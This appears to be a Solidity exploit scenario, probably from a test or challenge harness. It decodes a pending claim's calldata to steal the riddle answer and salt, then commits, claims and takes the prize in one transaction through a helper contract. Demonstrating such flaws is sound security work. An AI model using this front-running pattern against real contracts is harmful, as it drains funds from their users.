// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";
import {Riddle} from "../src/Riddle.sol";

/// Commits and claims from a contract, in one call.
contract AllAtOnce is Scenario {
    function exploit() internal override {
        bytes memory data = pendingClaim;
        bytes memory args = new bytes(data.length - 4);
        for (uint256 i; i < args.length; i++) {
            args[i] = data[i + 4];
        }
        (string memory answer, bytes32 salt) = abi.decode(args, (string, bytes32));
        new Snatcher(riddle, answer, salt);
    }
}

contract Snatcher {
    constructor(Riddle riddle, string memory answer, bytes32 salt) {
        riddle.commit(riddle.seal(answer, salt));
        riddle.claim(answer, salt);
        payable(msg.sender).transfer(address(this).balance);
    }

    receive() external payable {}
}
